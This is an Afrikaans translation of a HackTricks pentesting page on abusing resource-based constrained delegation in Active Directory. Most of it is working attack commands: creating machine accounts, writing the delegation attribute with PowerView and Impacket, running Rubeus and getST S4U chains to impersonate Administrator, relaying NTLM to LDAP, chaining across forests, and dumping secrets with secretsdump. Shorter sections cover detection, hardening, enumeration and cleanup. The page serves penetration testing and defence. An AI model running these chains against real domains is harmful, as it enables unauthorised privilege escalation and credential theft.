# <span class="translation-source-anchor" id="resource-based-constrained-delegation"></span>Hulpbron-gebaseerde beperkte delegering

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basics-of-resource-based-constrained-delegation"></span>Grondbeginsels van hulpbron-gebaseerde beperkte delegering

Hulpbron-gebaseerde beperkte delegering (RBCD) is soortgelyk aan [beperkte delegering](constrained-delegation.md), maar die vertrouensrigting is omgekeer. Tradisionele beperkte delegering teken aan na watter dienste ’n hoofentiteit mag delegeer; RBCD teken op die **teikenhulpbron** aan watter hoofentiteite gebruikers daarheen mag naboots.<sup>[[12]](#references)</sup>

Die teikenvoorwerp se _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ -kenmerk bevat ’n sekuriteitsbeskrywer wat die hoofentiteite identifiseer wat namens ander identiteite op daardie hulpbron mag optree.

Nog ’n belangrike verskil is dat ’n hoofentiteit met voldoende **skryfregte oor ’n masjienrekening** (`GenericAll`, `GenericWrite`, `WriteDacl`, `WriteProperty` en soortgelyke regte) moontlik _**msDS-AllowedToActOnBehalfOfOtherIdentity**_ kan instel. Die konfigurasie van tradisionele beperkte delegering vereis normaalweg meer bevoorregte administratiewe toegang.<sup>[[1]](#references)</sup>

Meer presies: die verandering van klassieke instellings vir beperkte delegering word normaalweg beheer deur `SeEnableDelegationPrivilege` op ’n domeinbeheerder, ’n reg wat gewoonlik deur hoogs bevoorregte administrateurs gehou word. RBCD verskuif die besluit na die teikenvoorwerp se sekuriteitsbeskrywer, dus kan skryftoegang tot die relevante rekenaarvoorwerpeienskap voldoende wees sonder daardie gebruikersreg.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="new-concepts"></span>Nuwe konsepte

Die **`TrustedToAuthForDelegation`** -vlag in `userAccountControl` word dikwels as ’n voorvereiste vir **S4U2Self** beskryf, maar dit is onvolledig.\
’n Dienshoofentiteit met ’n SPN kan S4U2Self aanvra sonder die vlag. Met `TrustedToAuthForDelegation` is die teruggestuurde dienstekaartjie **aanstuurbaar**; daarsonder is die kaartjie normaalweg **nie-aanstuurbaar**.<sup>[[5]](#references)</sup>

Tradisionele beperkte delegering verwerp ’n **nie-aanstuurbare TGS** in die S4U2Proxy-stap. RBCD kan daardie S4U2Self-kaartjie aanvaar wanneer die teiken se sekuriteitsbeskrywer die aanvraende diens magtig.<sup>[[1]](#references)[[2]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="attack-structure"></span>Aanvalstruktuur

> As jy **skryf-ekwivalente voorregte** oor ’n **rekenaarrekening** het, kan jy moontlik bevoorregte toegang tot daardie masjien verkry.

Aanvaar dat die aanvaller reeds **skryf-ekwivalente voorregte oor die slagofferrekenaarvoorwerp** het.

1. Die aanvaller **kompromitteer** ’n rekening met ’n **SPN** of **skep een** (“Diens A”). By verstek kan ’n geverifieerde domeingebruiker tot 10 rekenaarvoorwerpe skep, soos beheer deur **_MachineAccountQuota_**; ’n rekenaarvoorwerp verskaf outomaties bruikbare SPN’s.
2. Die aanvaller **misbruik sy WRITE-voorreg** oor die slagofferrekenaar (DiensB) om **hulpbron-gebaseerde beperkte delegering op te stel sodat DiensA enige gebruiker teen daardie slagofferrekenaar (DiensB) kan naboots** .
3. Die aanvaller gebruik Rubeus om ’n **volledige S4U-aanval** (S4U2Self en S4U2Proxy) van Diens A na Diens B uit te voer vir ’n gebruiker **met bevoorregte toegang tot Diens B**.
   1. S4U2Self (van die gekompromitteerde of geskepte SPN-rekening): vra ’n **TGS aan wat Administrateur aan Diens A verteenwoordig** (nie-aanstuurbaar).
   2. S4U2Proxy: gebruik daardie **nie-aanstuurbare TGS** om ’n dienstekaartjie aan te vra wat **Administrateur** aan die **slagoffer-gasheer** verteenwoordig.
   3. Die nie-aanstuurbare kaartjie kan steeds in hierdie RBCD-vloei werk omdat Diens A in die teikenhulpbron se sekuriteitsbeskrywer gemagtig is.
4. Die aanvaller kan **pass-the-ticket** en die gebruiker **naboots** om **toegang tot die slagoffer se ServiceB** te verkry.<sup>[[1]](#references)</sup>

`MachineAccountQuota=0` sluit die verstekroete vir rekenaarskepping, maar verwyder nie skryftoegangsregte oor die teikenrekenaarobjek of beheer oor ’n bestaande rekening nie. ’n Beheerde gewone gebruiker sonder ’n SPN kan soms as die delegerende prinsipaal gebruik word via die [SPN-less U2U-metode](#spn-less-cross-domain--cross-forest-rbcd), ook binne een domein. Dié roete vereis steeds ’n effektiewe RBCD-skryftoegangsreg, beheer oor die delegerende gebruiker se geloofsbriewe, ’n delegeerbare identiteit wat nageboots word, versoenbare Kerberos-enkripsiegedrag en ’n NT-hash-verandering wat ’n rekening ontwrig. Behandel dit as afsonderlike voorvereistes; ’n leë RBCD-kenmerk of ’n nulkwota bewys op sigself nóg sukses nóg veiligheid.

’n Bestaande RBCD-beskrywer kan ook ’n **groep** noem eerder as die delegerende rekenaar direk. As jy ’n rekenaarrekening met ’n SPN beheer en dit by daardie groep kan voeg, kan die nuwe lidmaatskap die delegeringsroete moontlik maak sonder om die teikenrekenaar se RBCD-kenmerk te verander. Gaan die groep se effektiewe ACL vir skryftoegang tot lidmaatskap na (insluitend deny-ACE’s), geneste lidmaatskap en tokenverversing, die beskrywer se trustee-SID, die gedelegeerde rekening se delegeringsbeperkings en die teikendiens se SPN voordat jy aflei dat die roete werk.

Om die _**MachineAccountQuota**_ van die domein na te gaan, kan jy die volgende gebruik:

```bash
Get-DomainObject -Identity "dc=domain,dc=local" -Domain domain.local | select MachineAccountQuota
```

## <span class="translation-source-anchor" id="attack"></span>Aanval

### <span class="translation-source-anchor" id="creating-a-computer-object"></span>Skep ’n rekenaarobjek

Jy kan ’n rekenaarobjek binne die domein skep met **[powermad](https://github.com/Kevin-Robertson/Powermad):**<sup>[[3]](#references)[[4]](#references)</sup>

```bash
import-module powermad
New-MachineAccount -MachineAccount SERVICEA -Password $(ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose

# Check if created
Get-DomainComputer SERVICEA
```

### <span class="translation-source-anchor" id="configuring-resource-based-constrained-delegation"></span>Konfigureer hulpbron-gebaseerde beperkte delegering

**Gebruik die Active Directory PowerShell-module**<sup>[[4]](#references)</sup>

```bash
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount SERVICEA$ #Assign delegation privileges
Get-ADComputer $targetComputer -Properties PrincipalsAllowedToDelegateToAccount #Check that it worked
```

**Gebruik powerview**<sup>[[3]](#references)</sup>

```bash
$ComputerSid = Get-DomainComputer FAKECOMPUTER -Properties objectsid | Select -Expand objectsid
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;$ComputerSid)"
$SDBytes = New-Object byte[] ($SD.BinaryLength)
$SD.GetBinaryForm($SDBytes, 0)
Get-DomainComputer $targetComputer | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes}

#Check that it worked
Get-DomainComputer $targetComputer -Properties 'msds-allowedtoactonbehalfofotheridentity'

msds-allowedtoactonbehalfofotheridentity
----------------------------------------
{1, 0, 4, 128...}
```

### <span class="translation-source-anchor" id="performing-a-complete-s4u-attack-windowsrubeus"></span>Voer ’n volledige S4U-aanval uit (Windows/Rubeus)

Eerstens het ons die nuwe rekenaarobjek met die wagwoord `123456` geskep, dus het ons die hash van daardie wagwoord nodig:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local
```

Dit sal die RC4- en AES-hashes vir daardie rekening vertoon.\
Nou kan die aanval uitgevoer word:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<aes256 hash> /aes128:<aes128 hash> /rc4:<rc4 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /domain:domain.local /ptt
```

Jy kan meer kaartjies vir meer dienste genereer deur net een keer te vra, met Rubeus se `/altservice`-parameter:

```bash
rubeus.exe s4u /user:FAKECOMPUTER$ /aes256:<AES 256 hash> /impersonateuser:administrator /msdsspn:cifs/victim.domain.local /altservice:krbtgt,cifs,host,http,winrm,RPCSS,wsman,ldap /domain:domain.local /ptt
```

> [!CAUTION]
> Gebruikers kan gemerk word as **"Rekening is sensitief en kan nie gedelegeer word nie."** As dié vlag geaktiveer is, kan die rekening nie deur hierdie delegeringsvloei nageboots word nie. BloodHound stel hierdie eienskap tydens ontleding bloot.

### <span class="translation-source-anchor" id="linux-tooling-end-to-end-rbcd-with-impacket-2024"></span>Linux-gereedskap: RBCD van begin tot einde met Impacket (2024+)

As jy vanaf Linux werk, kan jy die volledige RBCD-ketting met die amptelike Impacket-gereedskap uitvoer:<sup>[[6]](#references)[[7]](#references)</sup>

```bash
# 1) Create attacker-controlled machine account (respects MachineAccountQuota)
impacket-addcomputer -computer-name 'FAKE01$' -computer-pass 'P@ss123' -dc-ip 192.168.56.10 'domain.local/jdoe:Summer2025!'

# 2) Grant RBCD on the target computer to FAKE01$
#    -action write appends/sets the security descriptor for msDS-AllowedToActOnBehalfOfOtherIdentity
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -dc-ip 192.168.56.10 -action write 'domain.local/jdoe:Summer2025!'

# 3) Request an impersonation ticket (S4U2Self+S4U2Proxy) for a privileged user against the victim service
impacket-getST -spn cifs/victim.domain.local -impersonate Administrator -dc-ip 192.168.56.10 'domain.local/FAKE01$:P@ss123'

# 4) Use the ticket (ccache) against the target service
export KRB5CCNAME=$(pwd)/Administrator.ccache
# Example: dump local secrets via Kerberos (no NTLM)
impacket-secretsdump -k -no-pass Administrator@victim.domain.local
```

Notas
- As LDAP-ondertekening/LDAPS afgedwing word, gebruik `impacket-rbcd -use-ldaps ...`.
- Verkies AES-sleutels; baie moderne domeine beperk RC4. Impacket en Rubeus ondersteun albei vloei wat net AES gebruik.
- Impacket kan die `sname` ("AnySPN") vir sommige nutsmiddels herskryf, maar kry waar moontlik die korrekte SPN (bv. CIFS/LDAP/HTTP/HOST/MSSQLSvc).

### <span class="translation-source-anchor" id="reflective-rbcd-for-an-spn-less-kerberos-only-delegator"></span>Reflektiewe RBCD vir ’n Kerberos-slegs-delegator sonder ’n SPN

’n Gekompromitteerde gebruiker met **`msDS-AllowedToDelegateTo` maar sonder ’n SPN of `TrustedToAuthForDelegation`** kan nie die aanstuurbare bewyskaartjie voortbring wat nodig is vir [Kerberos-slegs-beperkte delegering](constrained-delegation.md#protocol-transition-vs-kerberos-only-constrained-delegation) met gewone S4U2Self.<sup>[[1]](#references)[[18]](#references)</sup> As daardie gebruiker RBCD op sy **eie** AD-objek kan skryf, kan ’n aanvallerbeheerde rekening met ’n SPN eers *na die gebruiker toe* delegeer.<sup>[[1]](#references)[[18]](#references)</sup> Hierdie RBCD-sprong lewer ’n aanstuurbare kaartjie vir die nagebootste gebruiker aan die rekening sonder ’n SPN, wat as bewys dien vir ’n tweede S4U2Proxy na ’n SPN in die gekompromitteerde rekening se klassieke delegasietoelaatlys.<sup>[[18]](#references)[[19]](#references)</sup>

Vir die eerste sprong sonder ’n SPN moet die helperrekening se S4U2Proxy-versoek **U2U** gebruik: `enc-tkt-in-skey` laat die KDC die kaartjie met die delegator se TGT-sessiesleutel enkripteer, eerder as om ’n SPN-sleutel op te soek.<sup>[[18]](#references)[[19]](#references)</sup> Die KDC benodig ook die RBCD-bis in `PA-PAC-OPTIONS`, die delegator se TGT en die S4U2Self-bewyskaartjie.<sup>[[18]](#references)[[20]](#references)</sup> Die outeur se Impacket-`getST.py`-vurk voeg `-nospn` en `-tgt` vir hierdie versoek by; ondersteuning vir `-nospn`/`-tgt` is in die stroomop-Impacket-PR #2324, gebruik dus die gekoppelde vurk eerder as om aan te neem dat die standaard-`getST.py` hierdie stap ondersteun.<sup>[[18]](#references)[[20]](#references)</sup>

Hierdie voorbeeld neem aan dat `svc_web` gekompromitteer is, sy eie RBCD-kenmerk kan wysig en toegelaat word om na `host/dc01.corp.local` te delegeer. Dit neem ook aan dat ’n helper met ’n SPN geskep kan word, RC4 toegelaat word en die gekose `Administrator` gedelegeer kan word. Versoek ’n **RC4-TGT** met die gekompromitteerde rekening se NT-hash. Voer die **eerste** `getST.py` vanaf die outeur se vurk uit; ondersoek die `describeTicket.py`-afvoer en vervang hieronder die **RC4-TGT-sessiesleutel** . Die laaste `getST.py` kan die standaard-Impacket-weergawe wees. Voer die TGT-versoek uit **voordat** jy die NT-hash verander; hierdie verandering ontwrig die diensrekening totdat sy wagwoord teruggestel word.<sup>[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

```bash
pypykatz crypto nt 'OldPass!'
getTGT.py -hashes ':<CURRENT_NT_HASH>' 'corp.local/svc_web' -dc-ip 10.0.0.10
describeTicket.py svc_web.ccache
addcomputer.py -computer-name 'HELPER$' -computer-pass 'HelperPass!' -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
rbcd.py -delegate-from 'HELPER$' -delegate-to svc_web -action write -dc-ip 10.0.0.10 'corp.local/svc_web:OldPass!'
changepasswd.py 'corp.local/svc_web:OldPass!@10.0.0.10' -newhashes ':<RC4_TGT_SESSION_KEY>'
python3 ./getST.py -u2u -impersonate Administrator -nospn svc_web -tgt svc_web.ccache -dc-ip 10.0.0.10 'corp.local/HELPER$:HelperPass!'
KRB5CCNAME=svc_web.ccache impacket-getST -impersonate Administrator -spn host/dc01.corp.local -additional-ticket 'Administrator@svc_web@CORP.LOCAL.ccache' -k -no-pass -dc-ip 10.0.0.10 'corp.local/svc_web'
```

Anders as die [SPN-lose RBCD-roete hieronder](#spn-less-cross-domain--cross-forest-rbcd), gebruik hierdie ketting die rekening sonder ’n SPN as die **RBCD-teiken en daarna die klassieke KCD-delegator**. Dit vereis steeds ’n ander beheerde rekening met ’n SPN. As `MachineAccountQuota=0`, kan ’n reeds beheerde rekening met ’n SPN die nuwe rekenaar vervang; ’n kwota van nul alleen verhoed nie hierdie roete nie.<sup>[[18]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="cross-domain--cross-forest-rbcd"></span>RBCD oor domeine en woude heen

As die **delegerende prinsipal** wat jy beheer in ’n **ander domein** (of selfs ’n **ander woud**) as die **hulpbronrekenaar** is, bly die misbruik **RBCD**, maar die kaartjie-vloei is nie meer die gewone enkeldomein-`S4U2Self -> S4U2Proxy` nie.

### <span class="translation-source-anchor" id="cross-domain-rbcd-configure-the-foreign-principal-by-sid"></span>RBCD oor domeine heen: stel die vreemde prinsipal met SID op

Wanneer jy `msDS-AllowedToActOnBehalfOfOtherIdentity` vanuit ’n **ander domein** instel, kan die vreemde rekenaar/gebruiker dalk **nie volgens naam** in die teikendomein se LDAP opgespoor word nie. Stel in daardie geval die delegeringsinskrywing op met die **SID** van die vreemde prinsipal in plaas van sy sAMAccountName/UPN.

Dit is veral relevant wanneer NTLM na LDAP herlei word met `ntlmrelayx.py`:<sup>[[9]](#references)</sup>

```bash
sudo ntlmrelayx.py -smb2support -t ldap://192.168.90.217 \
  --no-dump --no-da --no-validate-privs \
  --delegate-access \
  --escalate-user S-1-5-21-3104832133-133926542-3798009529-1106 \
  --sid
```

Notes:
- `--sid` sê vir `ntlmrelayx.py` om `--escalate-user` as ’n SID te behandel, wat vereis word wanneer die delegerende rekening buitelands is ten opsigte van die teikendomein.
- Selfs al wys die nutsprogram `User not found in LDAP`, kan die delegeringinskrywing steeds slaag omdat die sekuriteitsbeskrywer die buitelandse SID direk stoor.

### <span class="translation-source-anchor" id="cross-domain-rbcd-cross-realm-s4u-sequence"></span>RBCD tussen domeine: S4U-volgorde oor ryke heen

Sodra die buitelandse prinsipaal in `msDS-AllowedToActOnBehalfOfOtherIdentity` is, is die werkende vloei tussen domeine soos volg:<sup>[[9]](#references)[[13]](#references)</sup>

1. Kry ’n **TGT** vir die delegerende prinsipaal uit sy eie domein.
2. Vra ’n **verwysing-TGT** aan vir `krbtgt/<target-domain>`.
3. Vra ’n **S4U2Self-verwysing oor ryke heen** aan vir die nagebootste gebruiker op die teikendomein se DC.
4. Vra die werklike **S4U2Self** -kaartjie vir daardie gebruiker terug in die delegerende domein aan.
5. Voer **S4U2Proxy** in die delegerende domein uit om ’n verwysingskaartjie vir die teikendomein te kry.
6. Voer die finale **S4U2Proxy** op die teikendomein se DC uit om die dienskaartjie vir `cifs/host.target`, `host/host.target`, ensovoorts, te verkry.

Dit is waarom standaard Linux-nutsprogramme dikwels met RBCD tussen domeine misluk:<sup>[[9]](#references)</sup>
- die versoek se **realm** moet moontlik verskil van die realm van die TGT wat in die `TGS-REQ` gebruik word
- die ketting vereis **onafhanklike S4U2Proxy-stappe**, nie net `S4U2Self` of `S4U2Self` wat onmiddellik deur ’n enkele `S4U2Proxy` gevolg word nie

### <span class="translation-source-anchor" id="cross-domain-rbcd-from-linux"></span>RBCD tussen domeine vanaf Linux

Synacktiv het ’n Impacket-implementering van `getST.py` gepubliseer wat die volgorde oor ryke heen vanaf Linux weergee deur die twee KDC’s uitdruklik te hanteer:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py dev.asgard.local/rbcd_test\$:R[...]5 -k \
  -dc-ip 192.168.90.131 \
  -targetdc 192.168.90.217 \
  -targetdomain asgard.local \
  -impersonate thor_adm \
  -spn cifs/workstation.asgard.local

KRB5CCNAME=thor_adm@cifs_workstation.asgard.local@ASGARD.LOCAL.ccache \
  ./smbclient.py "asgard.local/thor_adm@workstation.asgard.local" \
  -k -no-pass -dc-ip 192.168.90.217
```

Die nuwe argumente in die praktyk is:
- `-dc-ip`: DC van die **delegerende** domein
- `-targetdomain`: domein van die **hulpbronrekenaar**
- `-targetdc`: DC van die **hulpbron** -domein

### <span class="translation-source-anchor" id="cross-forest-rbcd-limitations"></span>Beperkings van RBCD tussen woude

RBCD tussen woude het ’n belangrike beperking: **die nagebootste gebruiker moet aan dieselfde woud as die delegerende prinsipaal behoort**. Met ander woorde, as jou beheerde masjienrekening in `valhalla.local` is en die teikenhulpbron in `asgard.local` is, kan jy oor die algemeen **nie** arbitrêre `asgard.local`-gebruikers via RBCD na daardie hulpbron naboots nie.<sup>[[9]](#references)</sup>

Dit is steeds uitbuitbaar wanneer:
- die gebruiker uit die **delegerende woud** ’n **plaaslike administrateur** (of andersins bevoorreg) op die hulpbronbediener in die ander woud is
- ’n Trust laat die vereiste verifikasierek deurgaan, en die vreemde SID word in die teikenrekenaar se sekuriteitsbeskrywer aanvaar

### <span class="translation-source-anchor" id="cross-forest-rbcd-protocol-quirks"></span>Kruiswoud-RBCD-protokolafwykings

Kruiswoud-RBCD is nie bloot “kruisdomein plus ’n trust” nie. Die waargenome vloei sluit twee afwykings in wat algemene nutsgoed histories misgekyk het:<sup>[[9]](#references)</sup>

1. ’n Bykomende **S4U2Proxy** -versoek wat **`PA-PAC-OPTIONS=branch-aware`** stel
2. ’n Finale diensticket wat met **RC4** teruggestuur kan word, selfs wanneer ander etipes versoek is

Die praktiese vloei is:

1. Kry ’n TGT vir die delegerende prinsipeel in woud A.
2. Versoek **S4U2Self** vir die nagebootste gebruiker in woud A.
3. Versoek **S4U2Proxy** in woud A om ’n verwysing-TGT vir woud B te kry.
4. Stuur ’n tweede **S4U2Proxy** in woud A **sonder** die S4U2Self-kaartjie as ’n bykomende kaartjie, maar met `branch-aware` geaktiveer, om nog ’n verwysing-TGT vir woud B te kry.
5. Versoek opsioneel ’n gewone diensticket in woud B vir die delegerende prinsipeel (hierdie kaartjie is nie nodig vir die finale misbruik nie).
6. Gebruik die verwysingkaartjies van stappe 3 en 4 om die finale **S4U2Proxy** -kaartjie in woud B aan te vra vir die nagebootste gebruiker van woud A, vir die teiken-SPN.

### <span class="translation-source-anchor" id="cross-forest-rbcd-from-linux"></span>Kruiswoud-RBCD vanaf Linux

Dieselfde Synacktiv-Impacket-tak voeg ’n `-forest`-skakelaar vir hierdie logika by:<sup>[[9]](#references)[[11]](#references)</sup>

```bash
python3 ./getST.py -spn 'cifs/workstation.asgard.local' \
  -impersonate 'v_thor' \
  -dc-ip VALHALLA.local \
  valhalla.local/'desktop$' \
  -targetdc ASGARD.local \
  -targetdomain asgard.local \
  -aesKey 4[...]f \
  -forest
```

### <span class="translation-source-anchor" id="recursive-multi-domain-rbcd-3-domains"></span>Rekursiewe RBCD oor verskeie domeine (3+ domeine)

In **woude met verskeie domeine** kan sowel **S4U2Self** as **S4U2Proxy** **rekursief** wees, eerder as om ná een verwysing op te hou:

- **Rekursiewe S4U2Self**: die eerste `S4U2Self` word na die **domein van die nagebootste gebruiker** gestuur; tussenliggende ouer-/kind-oorgange word met gewone `TGS-REQ`-verwysings vir `krbtgt/<REALM>`, en die **finale `S4U2Self`** word in die **eie domein van die delegerende prinsipeel** gestuur.
- Dit beteken dat **net ’n TGT besit** vir ’n masjienrekening genoeg kan wees om ’n **admin van ’n ander domein in dieselfde woud** na te boots en `cifs/host`, `host/host`, `wsman/host`, ens. aan te vra.
- **Rekursiewe S4U2Proxy** volg die trustketting op dieselfde manier: tussenliggende oorgange hergebruik die vorige kaartjie as die TGT terwyl hulle die volgende `krbtgt/<REALM>` verwysing aanvra, en slegs die laaste oorgang lewer die finale diensticket terug.<sup>[[10]](#references)</sup>

’n Praktiese voorbeeld binne dieselfde woud is:

```bash
KRB5CCNAME=MIN-FRPERSO-01\$.ccache getST.py 'minus.sub.frperso.local/MIN-FRPERSO-01$' -k -no-pass \
  -impersonate Administrator@frperso.local -self \
  -altservice cifs/min-frperso-01.minus.sub.frperso.local

KRB5CCNAME=Administrator@frperso.local@cifs_min-frperso-01.minus.sub.frperso.local@MINUS.SUB.FRPERSO.LOCAL.ccache \
  smbclient.py frperso.local/Administrator@min-frperso-01.minus.sub.frperso.local -k -no-pass
```

### <span class="translation-source-anchor" id="spn-less-cross-domain--cross-forest-rbcd"></span>SPN-lose RBCD oor kruisdomeine / kruiswoude

As die **delegerende prinsipeel ’n gebruiker sonder ’n SPN is**, misluk die laaste rekursiewe `S4U2Self` met **`KDC_ERR_S_PRINCIPAL_UNKNOWN`**. Die oplossing is om **slegs die finale oorgang as `S4U2Self+U2U` te herprobeer**.<sup>[[10]](#references)</sup>

Kort weergawe van die misbruikketting:

1. Magtig met die **NT-hash** sodat die KDC na **RC4-HMAC (etype 23)** gestuur word.
2. Versoek eers **`-self -u2u`** en hou daardie kaartjie apart van die latere instaanstap.
3. Onttrek die **TGT-sessiesleutel** met `describeTicket.py`.
4. Vervang die gebruiker se **NT-hash** met daardie **sessiesleutel** deur `changepasswd.py -newhashes <session_key>`.
5. Hergebruik die `S4U2Self+U2U`-kaartjie as die **`-additional-ticket`** tydens ’n afsonderlike **`-proxy`** -versoek.

```bash
getST.py sub.frperso.local/Administrator -hashes ':<nthash>' \
  -impersonate Administrator@frperso.local -self -u2u
describeTicket.py Administrator.ccache
changepasswd.py sub.frperso.local/Administrator@sub-frperso-01.sub.frperso.local \
  -hashes ':<nthash>' -newhashes <tgt_session_key>
KRB5CCNAME=Administrator.ccache getST.py sub.frperso.local/Administrator -k -no-pass \
  -impersonate Administrator@frperso.local -proxy -proxydomain frpublic.local \
  -spn cifs/frpublic-01.frpublic.local -additional-ticket '<u2u_ticket.ccache>'
```

Operasionele voorbehoude:

- Wanneer die **eerste vertroude stap reeds ’n ander woud is**, verkies die **takbewuste** algoritme (`getST.py ... -forest`) om die inheemse Windows-gedrag na te boots. As die vreemde woud eers **later** in die ketting bereik word, kan die rekursiewe vloei wat nie takbewus is nie steeds werk.<sup>[[9]](#references)</sup>
- Op onlangse **Windows Server 2022/2025** -domeinbeheerders kan gedwonge RC4 misluk met **`KDC_ERR_ETYPE_NOSUPP`** weens die afskaffing van RC4; dit kan **RBCD sonder ’n SPN onmoontlik maak** , al werk klassieke RBCD met ’n SPN steeds met AES.<sup>[[15]](#references)</sup>
- Voer **`S4U2Self+U2U` uit voordat jy die gebruiker se hash/wagwoord verander**: `SamrChangePasswordUser` bereken nie die rekening se Kerberos-AES-sleutels **weer** nie, dus kan ’n wagwoordverandering vooraf latere kaartjieversoeke laat misluk.<sup>[[14]](#references)</sup>
- Die nagebootste rekening moet steeds **delegeerbaar** wees: **Protected Users** en rekeninge met **`NOT_DELEGATED`** / **"Rekening is sensitief en kan nie gedelegeer word nie"** blokkeer die ketting.

## <span class="translation-source-anchor" id="detection--hardening-notes"></span>Aantekeninge oor opsporing/verharding

- RBCD-roetes oor domeine/woude word gewoonlik steeds geskep deur **ACL-misbruik** of **aflos na LDAP**. Dwing **LDAP-ondertekening** en **LDAP-kanaalbinding** op domeinbeheerders af om algemene opstelroetes te breek.
- Oudit wie `msDS-AllowedToActOnBehalfOfOtherIdentity` op rekenaarobjekte kan skryf, en vind die gestoorde SID’s op, insluitend **vreemde sekuriteitsbeginsels**.
- In omgewings met baie trustverhoudings, hersien **Selektiewe verifikasie**, **SID-filtrering**, en of gebruikers van ’n vreemde woud **plaaslike administrateur** -regte op hulpbronbedieners het.

### <span class="translation-source-anchor" id="accessing"></span>Toegang verkry

Die laaste opdragreël sal die **volledige S4U-aanval uitvoer en die TGS** vanaf Administrator na die slagoffergasheer in **geheue** inspuit.\
In hierdie voorbeeld is ’n TGS vir die **CIFS** -diens vanaf Administrator aangevra, dus sal jy toegang tot **C$** hê:

```bash
ls \\victim.domain.local\C$
```

### <span class="translation-source-anchor" id="abuse-different-service-tickets"></span>Misbruik verskillende dienskaartjies

Vind meer uit oor die [**beskikbare dienskaartjies hier**](silver-ticket.md#available-services).

## <span class="translation-source-anchor" id="enumerating-auditing-and-cleanup"></span>Inventarisering, ouditering en opruiming

### <span class="translation-source-anchor" id="enumerate-computers-with-rbcd-configured"></span>Inventariseer rekenaars waarop RBCD opgestel is

PowerShell (dekodeer die SD om SID’s op te los):

```powershell
# List all computers with msDS-AllowedToActOnBehalfOfOtherIdentity set and resolve principals
Import-Module ActiveDirectory
Get-ADComputer -Filter * -Properties msDS-AllowedToActOnBehalfOfOtherIdentity |
  Where-Object { $_."msDS-AllowedToActOnBehalfOfOtherIdentity" } |
  ForEach-Object {
    $raw = $_."msDS-AllowedToActOnBehalfOfOtherIdentity"
    $sd  = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList $raw, 0
    $sd.DiscretionaryAcl | ForEach-Object {
      $sid  = $_.SecurityIdentifier
      try { $name = $sid.Translate([System.Security.Principal.NTAccount]) } catch { $name = $sid.Value }
      [PSCustomObject]@{ Computer=$_.ObjectDN; Principal=$name; SID=$sid.Value; Rights=$_.AccessMask }
    }
  }
```

Impacket (lees of maak leeg met een opdrag):

```bash
# Read who can delegate to VICTIM
impacket-rbcd -delegate-to 'VICTIM$' -action read 'domain.local/jdoe:Summer2025!'
```

### <span class="translation-source-anchor" id="cleanup--reset-rbcd"></span>RBCD skoonmaak / terugstel

- PowerShell (vee die kenmerk uit):

```powershell
Set-ADComputer $targetComputer -Clear 'msDS-AllowedToActOnBehalfOfOtherIdentity'
# Or using the friendly property
Set-ADComputer $targetComputer -PrincipalsAllowedToDelegateToAccount $null
```

- Impacket:

```bash
# Remove a specific principal from the SD
impacket-rbcd -delegate-to 'VICTIM$' -delegate-from 'FAKE01$' -action remove 'domain.local/jdoe:Summer2025!'
# Or flush the whole list
impacket-rbcd -delegate-to 'VICTIM$' -action flush 'domain.local/jdoe:Summer2025!'
```

## <span class="translation-source-anchor" id="kerberos-errors"></span>Kerberos-foute

- **`KDC_ERR_ETYPE_NOTSUPP`**: Dit beteken dat Kerberos ingestel is om nie DES of RC4 te gebruik nie, en dat jy slegs die RC4-hash verskaf. Verskaf minstens die AES256-hash aan Rubeus (of verskaf bloot die rc4-, aes128- en aes256-hashes). Voorbeeld: `[Rubeus.Program]::MainString("s4u /user:FAKECOMPUTER /aes256:CC648CF0F809EE1AA25C52E963AC0487E87AC32B1F71ACC5304C73BF566268DA /aes128:5FC3D06ED6E8EA2C9BB9CC301EA37AD4 /rc4:EF266C6B963C0BB683941032008AD47F /impersonateuser:Administrator /msdsspn:CIFS/M3DC.M3C.LOCAL /ptt".split())`
- **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** tydens `-self` vir ’n gewone gebruiker: die gedelegeerde prinsipal het waarskynlik **geen SPN nie**. Probeer die **laaste sprong** weer as **`S4U2Self+U2U`** in plaas van ’n gewone `S4U2Self`.<sup>[[10]](#references)</sup>
- **`KDC_ERR_ETYPE_NOSUPP`** tydens **RBCD sonder SPN**: onlangse DC’s kan die afgedwonge **RC4-HMAC** -roete verwerp wat die `S4U2Self+U2U` + sessiesleutelvervangings-truuk vereis. Probeer eerder ’n klassieke **SPN-gesteunde** RBCD-roete met AES.<sup>[[10]](#references)[[15]](#references)</sup>
- **`KRB_AP_ERR_SKEW`**: Dit beteken dat die tyd op die huidige rekenaar verskil van dié op die DC en dat Kerberos nie behoorlik werk nie.
- **`preauth_failed`**: Dit beteken dat die gegewe gebruikersnaam en hashes nie werk om aan te meld nie. Jy het dalk vergeet om die "$" by die gebruikersnaam in te sluit toe jy die hashes gegenereer het (`.\Rubeus.exe hash /password:123456 /user:FAKECOMPUTER$ /domain:domain.local`)
- **`KDC_ERR_BADOPTION`** tydens S4U2Proxy: Gaan die gedelegeerde rekening se delegeringsbeperkings, die aanstuurvlag van die bewyskaartjie en na of klassieke KCD of die teiken se RBCD-beskrywer hierdie sprong magtig. Dit is ’n **KDC-fout met delegeringsbeleid**, nie ’n toets van of die teikendiens loop en of die gebruiker toegang op toepassingsvlak het nie. ’n Ongeregistreerde teiken-SPN lei gewoonlik eerder tot **`KDC_ERR_S_PRINCIPAL_UNKNOWN`** .<sup>[[21]](#references)[[22]](#references)</sup>

